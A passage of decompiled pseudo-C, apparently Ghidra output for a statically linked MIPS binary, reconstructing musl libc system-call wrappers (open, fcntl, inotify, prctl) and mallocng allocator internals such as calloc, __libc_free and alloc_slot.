      else if (-1 < iVar1) {
        syscall(0);
      }
    }
    else if (-1 < iVar1) {
      __syscall3_constprop_0(iVar1,2,1);
    }
    goto LAB_0004293c;
  }
  if (__cmd < 0x11) {
    if (0xe < __cmd) {
LAB_000429bc:
      __syscall3_constprop_0(__fd,__cmd,in_a2);
      goto LAB_0004293c;
    }
  }
  else if (__cmd - 0x21U < 2) goto LAB_000429bc;
LAB_00042810:
  __syscall3_constprop_0(__fd,__cmd,in_a2);
LAB_0004293c:
  iVar1 = __syscall_ret();
  return iVar1;
}

// ---- open @ 000429ec ----

int open(char *__file,int __oflag,...)

{
  int iVar1;
  undefined4 in_a2;
  undefined4 uVar2;
  
  if (((__oflag & 0x100U) != 0) || (uVar2 = 0, (__oflag & 0x410000U) == 0x410000)) {
    uVar2 = in_a2;
  }
  iVar1 = __syscall_cp(0xfa5,__file,__oflag | 0x2000,uVar2,0,0,0);
  if ((-1 < iVar1) && ((__oflag & 0x80000U) != 0)) {
    syscall(0);
  }
  iVar1 = __syscall_ret(iVar1);
  return iVar1;
}

// ---- __syscall_ret @ 00042aa0 ----

uint __syscall_ret(uint param_1)

{
  int *piVar1;
  
  if (param_1 < 0xfffff001) {
    return param_1;
  }
  piVar1 = __errno_location();
  *piVar1 = -param_1;
  return 0xffffffff;
}

// ---- inotify_init1 @ 00042afc ----

int inotify_init1(int __flags)

{
  int iVar1;
  int in_a3;
  
  syscall(0);
  if (in_a3 == 0) {
    iVar1 = 0x10e9;
  }
  else {
    iVar1 = -0x10e9;
  }
  if ((iVar1 == -0x59) && (__flags == 0)) {
    syscall(0);
    if (in_a3 == 0) {
      iVar1 = 0x10bc;
    }
    else {
      iVar1 = -0x10bc;
    }
  }
  iVar1 = __syscall_ret(iVar1);
  return iVar1;
}

// ---- inotify_init @ 00042b70 ----
int inotify_init(void)

{
  int iVar1;
  
  iVar1 = inotify_init1(0);
  return iVar1;
}

// ---- inotify_add_watch @ 00042b8c ----

int inotify_add_watch(int __fd,char *__name,uint32_t __mask)

{
  int iVar1;
  undefined4 uVar2;
  int in_a3;
  
  syscall(0);
  if (in_a3 == 0) {
    uVar2 = 0x10bd;
  }
  else {
    uVar2 = 0xffffef43;
  }
  iVar1 = __syscall_ret(uVar2);
  return iVar1;
}

// ---- prctl @ 00042bcc ----

int prctl(int __option,...)

{
  int iVar1;
  undefined1 *puVar2;
  int in_a3;
  
  syscall(0);
  puVar2 = &DAT_00001060;
  if (in_a3 != 0) {
    puVar2 = (undefined1 *)0xffffefa0;
  }
  iVar1 = __syscall_ret(puVar2);
  return iVar1;
}

// ---- sysinfo @ 00042c44 ----

int sysinfo(sysinfo *__info)

{
  int iVar1;
  undefined4 uVar2;
  int in_a3;
  
  syscall(0);
  if (in_a3 == 0) {
    uVar2 = 0x1014;
  }
  else {
    uVar2 = 0xffffefec;
  }
  iVar1 = __syscall_ret(uVar2);
  return iVar1;
}

// ---- calloc @ 00042c84 ----

void * calloc(size_t __nmemb,size_t __size)

{
  void *pvVar1;
  int iVar2;
  int *piVar3;
  void *pvVar4;
  void *pvVar5;
  size_t sVar6;
  
  if ((__size == 0) || ((int)((ulonglong)__nmemb * (ulonglong)__size >> 0x20) == 0)) {
    sVar6 = __size * __nmemb;
    pvVar1 = malloc(sVar6);
    if ((pvVar1 != (void *)0x0) &&
       ((*(int *)PTR___malloc_replaced_000906e0 != 0 ||
        (iVar2 = __malloc_allzerop(pvVar1), iVar2 == 0)))) {
      pvVar4 = (void *)((int)pvVar1 + sVar6);
      if (0xfff < sVar6) {
        sVar6 = (uint)pvVar4 & 0xfff;
LAB_00042d24:
        pvVar4 = memset((void *)((int)pvVar4 - sVar6),0,sVar6);
        sVar6 = (int)pvVar4 - (int)pvVar1;
        if (0xfff < sVar6) {
          pvVar5 = (void *)((int)pvVar4 + -0x1000);
          iVar2 = 0x1000 - (int)pvVar4;
          do {
            sVar6 = (int)pvVar4 + iVar2;
            if ((*(int *)((int)pvVar4 + -8) != 0 || *(int *)((int)pvVar4 + -0x10) != 0) ||
                (*(int *)((int)pvVar4 + -4) != 0 || *(int *)((int)pvVar4 + -0xc) != 0))
            goto LAB_00042d24;
            pvVar4 = (void *)((int)pvVar4 + -0x10);
          } while (pvVar5 != pvVar4);
          sVar6 = 0;
          goto LAB_00042d24;
        }
      }
      pvVar1 = memset(pvVar1,0,sVar6);
      return pvVar1;
    }
  }
  else {
    pvVar1 = (void *)0x0;
    piVar3 = __errno_location();
    *piVar3 = 0xc;
  }
  return pvVar1;
}

// ---- free @ 00042de4 ----

void free(void *__ptr)

{
  __libc_free();
  return;
}

// ---- malloc @ 00042e00 ----

void * malloc(size_t __size)

{
  void *pvVar1;
  
  pvVar1 = (void *)__libc_malloc_impl();
  return pvVar1;
}

// ---- a_cas @ 00042e1c ----

void a_cas(int *param_1,int param_2,int param_3)

{
  SYNC(0);
  if (param_2 == *param_1) {
    *param_1 = param_3;
  }
  SYNC(0);
  return;
}

// ---- queue @ 00042e48 ----

void queue(int *param_1,int *param_2)

{
  undefined1 *in_zero;
  int *piVar1;
  int iVar2;
  
  if (param_2[1] == 0) goto LAB_00042e60;
  do {
    *in_zero = 0;
    trap(0);
LAB_00042e60:
  } while (*param_2 != 0);
  piVar1 = (int *)*param_1;
  if (piVar1 != (int *)0x0) {
    param_2[1] = (int)piVar1;
    iVar2 = *piVar1;
    *param_2 = iVar2;
    *(int **)(iVar2 + 4) = param_2;
    *(int **)param_2[1] = param_2;
    return;
  }
  param_2[1] = (int)param_2;
  *param_2 = (int)param_2;
  *param_1 = (int)param_2;
  return;
}

// ---- get_meta @ 00042eb0 ----

void get_meta(int *param_1)

{
  int *piVar1;
  undefined1 *in_zero;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  
  if (((uint)param_1 & 0xf) == 0) goto LAB_00042ed0;
LAB_00042ec8:
  do {
    do {
      do {
        do {
          *in_zero = 0;
          trap(0);
LAB_00042ed0:
          uVar4 = (uint)*(ushort *)((int)param_1 + -2);
          uVar5 = *(byte *)((int)param_1 + -3) & 0x1f;
        } while ((*(char *)(param_1 + -1) != '\0') &&
                ((uVar4 != 0 || (uVar4 = param_1[-2], (int)uVar4 < 0x10000))));
        uVar2 = param_1[uVar4 * -4 + -4];
        param_1 = param_1 + uVar4 * -4 + -4;
      } while (*(int **)(uVar2 + 8) != param_1);
      uVar3 = *(uint *)(uVar2 + 0x14);
      param_1 = (int *)(uint)(uVar3 >> 0x1b < uVar5);
    } while ((((param_1 != (int *)0x0) ||
              (param_1 = (int *)(*(uint *)(uVar2 + 0xc) >> uVar5 & 1), param_1 != (int *)0x0)) ||
             (param_1 = (int *)(*(uint *)(uVar2 + 0x10) >> uVar5 & 1), param_1 != (int *)0x0)) ||
            ((param_1 = (int *)(uVar2 & 0xfffff000),
             *param_1 != *(int *)PTR___malloc_context_000906f0 ||
             (piVar1 = param_1 + 1, param_1 = *(int **)(PTR___malloc_context_000906f0 + 4),
             (int *)*piVar1 != param_1))));
    uVar2 = uVar3 >> 0x14 & 0x3f;
    if (uVar2 < 0x30) {
      param_1 = (int *)(uint)*(ushort *)(PTR___malloc_size_classes_000906f4 + uVar2 * 2);
      if (((int)uVar4 < (int)((int)param_1 * uVar5)) ||
         (param_1 = (int *)(uint)((int)uVar4 < (int)((int)param_1 + (int)param_1 * uVar5)),
         param_1 == (int *)0x0)) goto LAB_00042ec8;
    }
    else {
      param_1 = (int *)0x3f00000;
      if ((uVar3 & 0x3f00000) != 0x3f00000) goto LAB_00042ec8;
    }
    param_1 = (int *)&DAT_000fffff;
    if (((uVar3 & 0xfffff) == 0) || (uVar4 <= (uVar3 & 0xfffff) * 0x100 - 1)) {
      return;
    }
  } while( true );
}

// ---- get_stride @ 0004302c ----

int get_stride(int param_1)

{
  uint uVar1;
  
  uVar1 = *(uint *)(param_1 + 0x14);
  if (((uVar1 & 0xf8000000) == 0) && ((uVar1 & 0xfffff) != 0)) {
    return (uVar1 & 0xfffff) * 0x1000 + -0x10;
  }
  return (uint)*(ushort *)(PTR___malloc_size_classes_000906f4 + (uVar1 >> 0x13 & 0x7e)) << 4;
}

// ---- nontrivial_free @ 00043088 ----

int * nontrivial_free(int *param_1,int *param_2,uint param_3)

{
  undefined1 *in_zero;
  undefined4 *puVar1;
  uint uVar2;
  char cVar5;
  undefined *puVar3;
  undefined4 uVar4;
  int iVar6;
  int extraout_v1;
  int *piVar7;
  int *piVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  int *piVar13;
  uint uVar14;
  undefined *unaff_s1;
  undefined *puVar15;
  undefined4 *local_18 [2];
  
  puVar15 = PTR___malloc_context_000906f0;
  uVar11 = param_2[5];
  uVar9 = 1 << (param_3 & 0x1f);
  uVar10 = uVar11 >> 0x1b;
  uVar12 = param_2[4] | param_2[3];
  piVar8 = (int *)(uVar11 >> 0x14 & 0x3f);
  piVar7 = param_1;
  if (uVar9 + uVar12 == (2 << uVar10) + -1) {
    puVar1 = (undefined4 *)(uVar11 & 0x4000000);
    uVar14 = (uint)(piVar8 < (int *)0x30);
    if (puVar1 == (undefined4 *)0x0) goto LAB_000433d0;
    piVar13 = (int *)param_2[1];
    if (uVar14 == 0) {
LAB_0004335c:
      if (piVar13 == (int *)0x0) goto LAB_00043268;
      unaff_s1 = puVar15;
      if (uVar14 == 0) goto LAB_0004336c;
LAB_000431b0:
      piVar8 = piVar8 + 3;
      puVar1 = (undefined4 *)(puVar15 + (int)piVar8 * 4);
      piVar7 = (int *)*puVar1;
      if (param_2 == piVar13) goto LAB_00043374;
      iVar6 = *param_2;
      *(int **)(iVar6 + 4) = piVar13;
      *piVar13 = iVar6;
      if (param_2 == (int *)*puVar1) {
        *puVar1 = piVar13;
      }
      while( true ) {
        param_2[1] = 0;
        *param_2 = 0;
        if (piVar7 != param_2) break;
        piVar8 = (int *)(puVar15 + (int)piVar8 * 4);
        iVar6 = *piVar8;
        if (iVar6 == 0) break;
        puVar1 = *(undefined4 **)(iVar6 + 0xc);
        unaff_s1 = puVar15;
        if (puVar1 == (undefined4 *)0x0) {
          uVar9 = (2 << (*(uint *)(*(int *)(iVar6 + 8) + 4) >> 0x1b)) - 1;
          do {
            uVar11 = *(uint *)(iVar6 + 0x10);
            uVar10 = a_cas();
          } while (uVar11 != uVar10);
          *(uint *)(iVar6 + 0xc) = uVar9 & uVar11;
          break;
        }
LAB_0004336c:
        *in_zero = 0;
        trap(0);
        puVar15 = unaff_s1;
LAB_00043374:
        *puVar1 = 0;
      }
LAB_00043268:
      uVar10 = param_2[5];
      uVar9 = uVar10 >> 0x14 & 0x3f;
      if (uVar9 < 0x30) {
        *(uint *)(puVar15 + (uVar9 + 0x3c) * 4) =
             (*(int *)(puVar15 + (uVar9 + 0x3c) * 4) - (uVar10 >> 0x1b)) + -1;
      }
      puVar1 = (undefined4 *)param_2[2];
      if ((uVar10 & 0xfffff) == 0) {
        uVar4 = get_meta(puVar1);
        *puVar1 = 0;
        nontrivial_free(local_18,uVar4,*(byte *)((int)puVar1 + -3) & 0x1f);
        puVar1 = local_18[0];
      }
      else {
        cVar5 = puVar15[0x1f0] + '\x01';
        if (puVar15[0x1f0] == -1) {
          puVar3 = PTR___malloc_context_000906f0;
          do {
            puVar3[0x1b0] = 0;
            puVar3 = puVar3 + 1;
          } while (puVar3 != puVar15 + 0x20);
          cVar5 = '\x01';
        }
        puVar15[0x1f0] = cVar5;
        if (uVar9 - 7 < 0x20) {
          puVar15[uVar9 + 0x1a9] = cVar5;
        }
      }
      *param_2 = 0;
      param_2[1] = 0;
      param_2[2] = 0;
      param_2[3] = 0;
      param_2[4] = 0;
      param_2[5] = 0;
      queue(puVar15 + 0x10,param_2);
      *param_1 = (int)puVar1;
      param_1[1] = extraout_v1;
      return param_1;
    }
    uVar2 = get_stride(param_2);
    piVar7 = (int *)((int)piVar8 * 2);
    puVar1 = (undefined4 *)&DAT_000f0000;
    if (((uVar2 < (uint)*(ushort *)(PTR___malloc_size_classes_000906f4 + (int)piVar7) << 4) ||
        (puVar1 = (undefined4 *)&DAT_000fffff, (uVar11 & 0xfffff) == 0)) ||
       (puVar1 = (undefined4 *)((int)piVar8 + -7), param_2 != piVar13)) goto LAB_0004335c;
    if (((&DAT_0000001f < puVar1) || ((byte)(puVar15 + (int)piVar8)[0x1c9] < 100)) ||
       (((uVar10 + 1) * 9 <= *(uint *)(puVar15 + (int)(piVar8 + 0xf) * 4) &&
        ((int)(uVar10 + 1) < 0x14)))) goto LAB_000431b0;
    if (uVar12 != 0) goto LAB_00043418;
  }
  else {
LAB_000433d0:
    puVar1 = (undefined4 *)(uint)(piVar8 < (int *)0x30);
    if (uVar12 != 0) goto LAB_00043418;
    if (puVar1 == (undefined4 *)0x0) goto LAB_0004336c;
  }
  if (*(int **)(PTR___malloc_context_000906f0 + (int)(piVar8 + 3) * 4) != param_2) {
    queue(PTR___malloc_context_000906f0 + (int)(piVar8 + 3) * 4,param_2);
  }
LAB_00043418:
  SYNC(0);
  param_2[4] = uVar9 | param_2[4];
  SYNC(0);
  *param_1 = 0;
  param_1[1] = 0;
  return param_1;
}

// ---- __libc_free @ 00043454 ----

void __libc_free(int param_1)

{
  undefined *puVar1;
  undefined1 *in_zero;
  int iVar2;
  int iVar3;
  int iVar4;
  int *piVar5;
  char *pcVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  int iVar10;
  uint uVar11;
  uint uVar12;
  void *local_38;
  size_t local_34;
  int local_30;
  
  if (param_1 == 0) {
    return;
  }
  iVar2 = get_meta();
  uVar7 = (uint)*(byte *)(param_1 + -3);
  uVar9 = uVar7 & 0x1f;
  iVar3 = get_stride(iVar2);
  uVar7 = uVar7 >> 5;
  iVar10 = *(int *)(iVar2 + 8) + 0x10 + uVar9 * iVar3;
  pcVar6 = (char *)(iVar10 + iVar3 + -4);
  if (4 < uVar7) {
    if (uVar7 != 5) {
      *in_zero = 0;
      trap(0);
    }
    uVar7 = *(uint *)(pcVar6 + -4);
    if (uVar7 < 5) {
      *in_zero = 0;
      trap(0);
    }
    if (pcVar6[-5] != '\0') {
      *in_zero = 0;
      trap(0);
    }
  }
  if ((uint)((int)pcVar6 - param_1) < uVar7) {
    *in_zero = 0;
    trap(0);
  }
  if (pcVar6[-uVar7] != '\0') {
    *in_zero = 0;
    trap(0);
  }
  if (*pcVar6 != '\0') {
    *in_zero = 0;
    trap(0);
  }
  puVar1 = PTR___libc_00090698;
  uVar7 = *(uint *)(iVar2 + 0x14);
  *(undefined1 *)(param_1 + -3) = 0xff;
  iVar4 = *(int *)(puVar1 + 0x1c);
  uVar12 = 1 << uVar9;
  *(undefined2 *)(param_1 + -2) = 0;
  if (((uint)(iVar4 << 1) <= ((uint)pcVar6 ^ iVar10 - 1U)) &&
     ((*(uint *)(iVar2 + 0x14) & 0xf8000000) != 0)) {
    uVar11 = -iVar10 & iVar4 - 1U;
    uVar8 = (iVar3 + -4) - uVar11 & -iVar4;
    if (uVar8 != 0) {
      piVar5 = __errno_location();
      local_30 = *piVar5;
      madvise((void *)(iVar10 + uVar11),uVar8,8);
      *piVar5 = local_30;
    }
  }
  do {
    uVar11 = *(uint *)(iVar2 + 0x10);
    uVar8 = *(uint *)(iVar2 + 0xc) | uVar11;
    if ((uVar12 & uVar8) != 0) {
      *in_zero = 0;
      trap(0);
    }
    if ((uVar11 == 0) || (uVar12 + uVar8 == (2 << (uVar7 >> 0x1b)) + -1)) {
      if (puVar1[3] != '\0') {
        __lock(PTR___malloc_lock_000906fc);
      }
      nontrivial_free(&local_38,iVar2,uVar9);
      __unlock(PTR___malloc_lock_000906fc);
      if (local_34 == 0) {
        return;
      }
      piVar5 = __errno_location();
      iVar2 = *piVar5;
      munmap(local_38,local_34);
      *piVar5 = iVar2;
      return;
    }
    if (puVar1[3] == '\0') {
      *(uint *)(iVar2 + 0x10) = uVar12 + uVar11;
      return;
    }
    uVar8 = a_cas();
  } while (uVar11 != uVar8);
  return;
}

// ---- queue @ 00043798 ----

void queue(int *param_1,int *param_2)

{
  undefined1 *in_zero;
  int *piVar1;
  int iVar2;
  
  if (param_2[1] == 0) goto LAB_000437b0;
  do {
    *in_zero = 0;
    trap(0);
LAB_000437b0:
  } while (*param_2 != 0);
  piVar1 = (int *)*param_1;
  if (piVar1 != (int *)0x0) {
    param_2[1] = (int)piVar1;
    iVar2 = *piVar1;
    *param_2 = iVar2;
    *(int **)(iVar2 + 4) = param_2;
    *(int **)param_2[1] = param_2;
    return;
  }
  param_2[1] = (int)param_2;
  *param_2 = (int)param_2;
  *param_1 = (int)param_2;
  return;
}

// ---- get_stride @ 00043800 ----

int get_stride(int param_1)

{
  uint uVar1;
  
  uVar1 = *(uint *)(param_1 + 0x14);
  if (((uVar1 & 0xf8000000) == 0) && ((uVar1 & 0xfffff) != 0)) {
    return (uVar1 & 0xfffff) * 0x1000 + -0x10;
  }
  return (uint)*(ushort *)(PTR___malloc_size_classes_000906f4 + (uVar1 >> 0x13 & 0x7e)) << 4;
}

// ---- enframe @ 0004385c ----

void enframe(int param_1,int param_2,int param_3,uint param_4)

{
  undefined1 *in_zero;
  int iVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  
  iVar3 = param_1;
  iVar1 = get_stride();
  uVar4 = (iVar1 - param_3) - 4;
  uVar6 = uVar4 >> 4;
  iVar2 = *(int *)(param_1 + 8) + 0x10 + param_2 * iVar1;
  iVar1 = iVar2 + iVar1 + -4;
  if (*(char *)(iVar2 + -3) != '\0') {
    param_4 = *(ushort *)(iVar2 + -2) + 1;
  }
  param_4 = param_4 & 0xff;
  if (*(char *)(iVar2 + -4) == '\0') goto LAB_000438e4;
  do {
    *in_zero = 0;
    trap(0);
LAB_000438e4:
    if (param_4 <= uVar6) break;
    uVar5 = uVar4 >> 5 | uVar6;
    uVar5 = uVar5 >> 2 | uVar5;
    uVar4 = uVar5 >> 4;
    param_4 = param_4 & (uVar4 | uVar5);
    if (uVar6 < param_4) {
      param_4 = (param_4 - uVar6) - 1;
    }
    uVar6 = (uint)(uVar6 < param_4);
  } while (uVar6 != 0);
  if (param_4 != 0) {
    *(short *)(iVar2 + -2) = (short)param_4;
    *(undefined1 *)(iVar2 + -3) = 0xe0;
    iVar2 = iVar2 + param_4 * 0x10;
    *(undefined1 *)(iVar2 + -4) = 0;
  }
  iVar3 = *(int *)(iVar3 + 8);
  *(char *)(iVar2 + -3) = (char)param_2;
  *(short *)(iVar2 + -2) = (short)((uint)(iVar2 - (iVar3 + 0x10)) >> 4);
  iVar3 = (iVar1 - iVar2) - param_3;
  if ((iVar1 - iVar2 != param_3) && (*(undefined1 *)(iVar1 - iVar3) = 0, 4 < iVar3)) {
    *(int *)(iVar1 + -4) = iVar3;
    *(undefined1 *)(iVar1 + -5) = 0;
    iVar3 = 5;
  }
  *(byte *)(iVar2 + -3) = (*(byte *)(iVar2 + -3) & 0x1f) + (char)iVar3 * ' ';
  return;
}

// ---- size_to_class @ 000439b0 ----

uint size_to_class(int param_1)

{
  uint uVar1;
  uint uVar2;
  int iVar3;
  uint uVar4;
  
  uVar1 = param_1 + 3U >> 4;
  uVar4 = uVar1 + 1;
  if (0x9f < param_1 + 3U) {
    uVar2 = uVar4 >> 2 | uVar4 >> 1;
    uVar2 = uVar2 | uVar2 >> 2;
    uVar2 = uVar2 | uVar2 >> 4;
    uVar2 = uVar2 | uVar2 >> 8;
    uVar2 = uVar2 | uVar2 >> 0x10;
    uVar1 = ((char)PTR_DAT_0008ffd0[((uVar2 + 1 & ~uVar2) * 0x76be629 >> 0x1b) - 0x3360] + -1) * 4;
    iVar3 = ((char)PTR_DAT_0008ffd0[((uVar2 + 1 & ~uVar2) * 0x76be629 >> 0x1b) - 0x3360] + -1) * 8;
    if (*(ushort *)(PTR___malloc_size_classes_000906f4 + (uVar1 + 1) * 2) < uVar4) {
      uVar1 = uVar1 + 2;
      iVar3 = uVar1 * 2;
    }
    if (*(ushort *)(PTR___malloc_size_classes_000906f4 + iVar3) < uVar4) {
      uVar1 = uVar1 + 1;
    }
  }
  return uVar1;
}

// ---- wrlock @ 00043a88 ----

void wrlock(void)

{
  if (PTR___libc_00090698[3] != '\0') {
    __lock(PTR___malloc_lock_000906fc);
    return;
  }
  return;
}

// ---- step_seq @ 00043ad0 ----

void step_seq(void)

{
  undefined *puVar1;
  undefined *puVar2;
  char cVar3;
  undefined *puVar4;
  
  puVar1 = PTR___malloc_context_000906f0;
  if (PTR___malloc_context_000906f0[0x1f0] == -1) {
    puVar4 = PTR___malloc_context_000906f0 + 0x20;
    puVar2 = PTR___malloc_context_000906f0;
    do {
      puVar2[0x1b0] = 0;
      puVar2 = puVar2 + 1;
    } while (puVar2 != puVar4);
    cVar3 = '\x01';
  }
  else {
    cVar3 = PTR___malloc_context_000906f0[0x1f0] + '\x01';
  }
  puVar1[0x1f0] = cVar3;
  return;
}

// ---- __malloc_atfork @ 00043b20 ----

void __malloc_atfork(int param_1)

{
  if (param_1 < 0) {
    wrlock();
    return;
  }
  if (param_1 != 0) {
    *(undefined4 *)PTR___malloc_lock_000906fc = 0;
    return;
  }
  __unlock(PTR___malloc_lock_000906fc);
  return;
}

// ---- __malloc_alloc_meta @ 00043b70 ----

int * __malloc_alloc_meta(void)

{
  bool bVar1;
  undefined *puVar2;
  undefined *puVar3;
  int *piVar4;
  void *pvVar5;
  int *piVar6;
  undefined4 uVar7;
  int iVar8;
  int in_a3;
  int iVar9;
  uint __len;
  undefined4 *__addr;
  undefined4 local_28;
  int local_24;
  
  puVar3 = PTR___malloc_context_000906f0;
  puVar2 = PTR___libc_00090698;
  if (*(int *)(PTR___malloc_context_000906f0 + 8) == 0) {
    local_24 = (int)&local_28 * 0x41c64e6d;
    local_28 = 0;
    iVar9 = 0;
    while( true ) {
      piVar6 = (int *)(*(int *)(puVar2 + 8) + iVar9);
      iVar8 = *piVar6;
      if (iVar8 == 0) break;
      if (iVar8 == 0x19) {
        memcpy(&local_28,(void *)(piVar6[1] + 8),8);
      }
      iVar9 = iVar9 + 8;
    }
    *(int *)(puVar3 + 4) = local_24;
    *(undefined4 *)puVar3 = local_28;
    *(undefined4 *)(puVar3 + 8) = 1;
  }
  piVar6 = *(int **)(puVar3 + 0x10);
  __len = *(uint *)(puVar2 + 0x1c);
  if (piVar6 == (int *)0x0) {
    if (*(int *)(puVar3 + 0x18) == 0) {
      if (__len < 0x1000) {
        __len = 0x1000;
      }
      bVar1 = true;
      if ((*(int *)(puVar3 + 0x1c) == 0) && (iVar9 = *(int *)(puVar3 + 500), iVar9 != -1)) {
        iVar8 = iVar9 + __len;
        if (iVar9 == 0) {
          syscall(0);
          iVar8 = 0xfcd;
          if (in_a3 != 0) {
            iVar8 = -0xfcd;
          }
          iVar8 = (-iVar8 & __len - 1) + iVar8;
          *(int *)(puVar3 + 500) = iVar8;
          iVar8 = __len * 2 + iVar8;
          bVar1 = true;
        }
        else {
          bVar1 = false;
        }
        iVar9 = 0xfcd;
        syscall(0);
        if (in_a3 != 0) {
          iVar9 = -0xfcd;
        }
        if (iVar8 == iVar9) {
          if (bVar1) {
            mmap64(*(void **)(puVar3 + 500),__len,0,0x812,-1,0);
          }
          *(int *)(puVar3 + 500) = iVar8;
          *(uint *)(puVar3 + 0x2c) = iVar8 - __len;
          *(uint *)(puVar3 + 0x1c) = __len >> 0xc;
          bVar1 = false;
        }
        else {
          *(undefined4 *)(puVar3 + 500) = 0xffffffff;
          bVar1 = true;
        }
      }
      if (*(int *)(puVar3 + 0x1c) == 0) {
        iVar9 = 2 << (*(uint *)(puVar3 + 0x20) & 0x1f);
        pvVar5 = mmap64((void *)0x0,__len * iVar9,0,0x802,-1,0);
        if (pvVar5 == (void *)0xffffffff) {
          return (int *)0x0;
        }
        *(uint *)(puVar3 + 0x2c) = (int)pvVar5 + __len;
        *(uint *)(puVar3 + 0x1c) = (iVar9 + -1) * (__len >> 0xc);
        *(int *)(puVar3 + 0x20) = *(int *)(puVar3 + 0x20) + 1;
      }
      __addr = *(undefined4 **)(puVar3 + 0x2c);
      if ((((((uint)__addr & __len - 1) == 0) && (bVar1)) &&
          (iVar9 = mprotect(__addr,__len,3), iVar9 != 0)) &&
         (piVar6 = __errno_location(), *piVar6 != 0x59)) {
        return (int *)0x0;
      }
      *(int *)(puVar3 + 0x1c) = *(int *)(puVar3 + 0x1c) + -1;
      *(undefined4 **)(puVar3 + 0x2c) = __addr + 0x400;
      if (*(int *)(puVar3 + 0x28) == 0) {
        *(undefined4 **)(puVar3 + 0x24) = __addr;
      }
      else {
        *(undefined4 **)(*(int *)(puVar3 + 0x28) + 8) = __addr;
      }
      uVar7 = *(undefined4 *)(puVar3 + 4);
      *(undefined4 **)(puVar3 + 0x28) = __addr;
      *__addr = *(undefined4 *)puVar3;
      __addr[1] = uVar7;
      __addr[3] = 0xaa;
      *(undefined4 *)(puVar3 + 0x18) = 0xaa;
      *(undefined4 **)(puVar3 + 0x14) = __addr + 4;
    }
    piVar6 = *(int **)(puVar3 + 0x14);
    *(int *)(puVar3 + 0x18) = *(int *)(puVar3 + 0x18) + -1;
    *(int **)(puVar3 + 0x14) = piVar6 + 6;
  }
  else {
    piVar4 = (int *)piVar6[1];
    if (piVar6 == piVar4) {
      *(undefined4 *)(puVar3 + 0x10) = 0;
    }
    else {
      iVar9 = *piVar6;
      *(int **)(iVar9 + 4) = piVar4;
      *piVar4 = iVar9;
      if (piVar6 == *(int **)(puVar3 + 0x10)) {
        *(int **)(puVar3 + 0x10) = piVar4;
      }
    }
  }
  piVar6[1] = 0;
  *piVar6 = 0;
  return piVar6;
}

// ---- alloc_slot @ 00043f18 ----

int alloc_slot(uint param_1,int param_2)

{
  byte bVar1;
  undefined *puVar2;
  undefined *puVar3;
  undefined1 *in_zero;
  int *piVar4;
  uint uVar5;
  undefined4 *puVar6;
  int iVar7;
  uint uVar8;
  int *piVar9;
  char cVar10;
  undefined4 *puVar11;
  undefined4 *puVar12;
  int iVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  uint uVar17;
  int iVar18;
  uint uVar19;
  uint uVar20;
  
  puVar2 = PTR___malloc_context_000906f0;
  iVar18 = param_1 + 0xc;
  puVar11 = (undefined4 *)(PTR___malloc_context_000906f0 + iVar18 * 4);
  piVar4 = (int *)*puVar11;
  if (piVar4 != (int *)0x0) {
    uVar8 = piVar4[3];
    if (uVar8 != 0) goto LAB_00044418;
    piVar9 = (int *)piVar4[1];
    if (piVar4[4] != 0) {
      *puVar11 = piVar9;
LAB_00044270:
      uVar19 = piVar9[4];
      if ((uVar19 == (2 << ((uint)piVar9[5] >> 0x1b)) - 1U) && ((piVar9[5] & 0x4000000U) != 0)) {
        piVar9 = (int *)piVar9[1];
        uVar19 = piVar9[4];
        *(int **)(puVar2 + iVar18 * 4) = piVar9;
      }
      uVar14 = piVar9[2];
      uVar8 = *(uint *)(uVar14 + 4) >> 0x1b;
      piVar4 = piVar9;
      if (((2 << uVar8) - 1U & uVar19) == 0) {
        piVar4 = (int *)piVar9[1];
        if (piVar9 == piVar4) goto LAB_00044308;
        *(int **)(puVar2 + iVar18 * 4) = piVar4;
      }
      do {
        uVar8 = piVar4[3];
        piVar9 = (int *)0x2;
        if (uVar8 == 0) {
          iVar13 = 2 << (*(uint *)(piVar4[2] + 4) >> 0x1b);
          piVar9 = (int *)-iVar13;
          do {
            uVar8 = piVar4[4];
            uVar14 = (uint)piVar9 & uVar8;
            SYNC(0);
            uVar19 = piVar4[4];
            if (uVar8 == uVar19) {
              piVar4[4] = uVar14;
              uVar14 = 1;
            }
            SYNC(0);
          } while (uVar8 != uVar19);
          uVar8 = iVar13 - 1U & uVar8;
          piVar4[3] = uVar8;
          if (uVar8 != 0) goto code_r0x000443e4;
        }
        *in_zero = 0;
        trap(0);
        piVar4 = piVar9;
LAB_00044308:
        iVar13 = uVar8 + 2;
        uVar8 = iVar13 * (uint)*(ushort *)
                                (PTR___malloc_size_classes_000906f4 +
                                ((uint)piVar4[5] >> 0x13 & 0x7e)) * 0x10 + 0x10;
        while (uVar19 = (uint)*(ushort *)
                               (PTR___malloc_size_classes_000906f4 +
                               ((uint)piVar4[5] >> 0x13 & 0x7e)) * 0x10 + uVar8,
              (int)(uVar19 - 1 ^ uVar8) < 0x1000) {
          iVar13 = iVar13 + 1;
          uVar8 = uVar19;
        }
        iVar7 = ((uint)piVar4[5] >> 0x1b) + 1;
        if (iVar13 < iVar7) {
          iVar7 = iVar13;
        }
        *(byte *)(uVar14 + 4) = *(byte *)(uVar14 + 4) & 7 | ((char)iVar7 + -1) * '\b';
      } while( true );
    }
    if (piVar4 == piVar9) {
      *puVar11 = 0;
    }
    else {
      iVar13 = *piVar4;
      *(int **)(iVar13 + 4) = piVar9;
      *piVar9 = iVar13;
      if (piVar4 == (int *)*puVar11) {
        *puVar11 = piVar9;
      }
    }
    *piVar4 = 0;
    piVar4[1] = 0;
    piVar9 = *(int **)(puVar2 + iVar18 * 4);
    if (piVar9 != (int *)0x0) goto LAB_00044270;
  }
  goto LAB_00043fe0;
code_r0x000443e4:
  uVar19 = (uint)piVar4[5] >> 0x14 & 0x3f;
  if ((uVar19 - 7 < 0x20) && (puVar2[uVar19 + 0x1c9] != '\0')) {
    puVar2[uVar19 + 0x1c9] = puVar2[uVar19 + 0x1c9] + -1;
  }
LAB_00044418:
  uVar19 = -uVar8 & uVar8;
  piVar4[3] = uVar8 - uVar19;
  if (uVar19 != 0) {
    return (int)(char)PTR_DAT_0008ffd0[((-uVar19 & uVar19) * 0x76be629 >> 0x1b) - 0x3360];
  }
LAB_00043fe0:
  puVar3 = PTR___malloc_size_classes_000906f4;
